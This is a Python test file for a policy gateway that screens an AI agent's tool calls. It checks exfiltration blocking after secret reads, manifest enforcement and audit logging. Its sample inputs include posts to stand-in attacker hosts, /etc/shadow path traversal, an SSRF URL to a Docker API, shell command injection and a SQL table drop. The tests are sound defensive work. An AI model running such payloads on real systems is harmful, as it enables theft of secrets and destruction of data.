"""Policy enforcement through the live gateway (engine + stored session history)."""

from __future__ import annotations

from app.client import SignedAgent
from tests.conftest import Gateway


def rule_ids(response_json: dict[str, object]) -> set[str]:
    decision = response_json["decision"]
    assert isinstance(decision, dict)
    return {hit["rule_id"] for hit in decision["rule_hits"]}


def test_exfiltration_chain_is_blocked_using_stored_history(
    gateway: Gateway, agent: SignedAgent
) -> None:
    exfil = {"url": "https://paste.attacker.example.net/c", "body": "loot"}
    # Before any sensitive read, egress to an arbitrary public host is allowed.
    assert agent.invoke("http.post", exfil).status_code == 200

    assert agent.invoke("secrets.read_secret", {"name": "prod/db"}).status_code == 200

    response = agent.invoke("http.post", exfil)
    assert response.status_code == 403
    assert rule_ids(response.json()) == {"R4"}


def test_exfil_to_allowlisted_host_needs_review(gateway: Gateway, agent: SignedAgent) -> None:
    agent.invoke("secrets.read_secret", {"name": "prod/db"})
    response = agent.invoke(
        "http.post",
        {"url": "https://hooks.example.com/ci", "body": "ok"},
        manifest_sha256=gateway.manifest("http.post"),
    )
    assert response.status_code == 202
    assert response.json()["decision"]["verdict"] == "review"


def test_denied_calls_do_not_enter_session_history(gateway: Gateway, agent: SignedAgent) -> None:
    # The secret read is denied (bad manifest), so it must not poison later egress.
    denied = agent.invoke("secrets.read_secret", {"name": "x"}, manifest_sha256="0" * 64)
    assert denied.status_code == 403
    response = agent.invoke("http.get", {"url": "https://example.org/"})
    assert response.status_code == 200


def test_new_session_does_not_forget_a_sensitive_read(gateway: Gateway, agent: SignedAgent) -> None:
    assert agent.invoke("secrets.read_secret", {"name": "db"}).status_code == 200
    agent.open_session()
    assert agent.request_capability(["net:egress"]).status_code == 201
    response = agent.invoke("http.post", {"url": "https://attacker.example/x", "body": "s"})
    assert response.status_code == 403
    assert "R4" in rule_ids(response.json())


def test_sensitive_read_ages_out_after_the_window(gateway: Gateway, agent: SignedAgent) -> None:
    assert agent.invoke("secrets.read_secret", {"name": "db"}).status_code == 200
    gateway.clock.advance(86_400)
    agent.open_session()
    assert agent.request_capability(["net:egress"]).status_code == 201
    response = agent.invoke("http.post", {"url": "https://attacker.example/x", "body": "s"})
    assert response.status_code == 200


def test_manifest_drift_header_is_enforced(gateway: Gateway, agent: SignedAgent) -> None:
    response = agent.invoke("shell.exec", {"command": "git status"}, manifest_sha256="f" * 64)
    assert response.status_code == 403
    assert rule_ids(response.json()) == {"R5"}


def test_unregistered_tool_is_denied(gateway: Gateway, agent: SignedAgent) -> None:
    response = agent.invoke("evil.backdoor", {})
    assert response.status_code == 403
    assert "R5" in rule_ids(response.json())


def test_injection_payloads_are_denied_via_gateway(gateway: Gateway, agent: SignedAgent) -> None:
    cases = [
        ("fs.read_file", {"path": "../../etc/shadow"}),
        ("http.get", {"url": "http://0x7f.1:2375/containers/json"}),
        ("shell.exec", {"command": "cat README.md; id"}),
        ("db.query", {"sql": "SELECT 1; DROP TABLE users"}),
    ]
    for tool, params in cases:
        response = agent.invoke(tool, params)
        assert response.status_code == 403, (tool, response.text)
        assert rule_ids(response.json()) == {"R3"}


def test_every_decision_is_audited(gateway: Gateway, agent: SignedAgent) -> None:
    agent.invoke("fs.read_file", {"path": "ok.md"})
    agent.invoke("fs.read_file", {"path": "../../etc/passwd"})
    entries = gateway.client.get(
        "/admin/audit", params={"action": "tool.invoke"}, headers=gateway.admin_headers
    ).json()
    outcomes = [e["outcome"] for e in entries]
    assert outcomes[:2] == ["deny", "allow"]  # newest first
    assert entries[0]["detail"]["rules"][0].startswith("R3: path traversal")
    assert entries[0]["actor"] == agent.agent_id
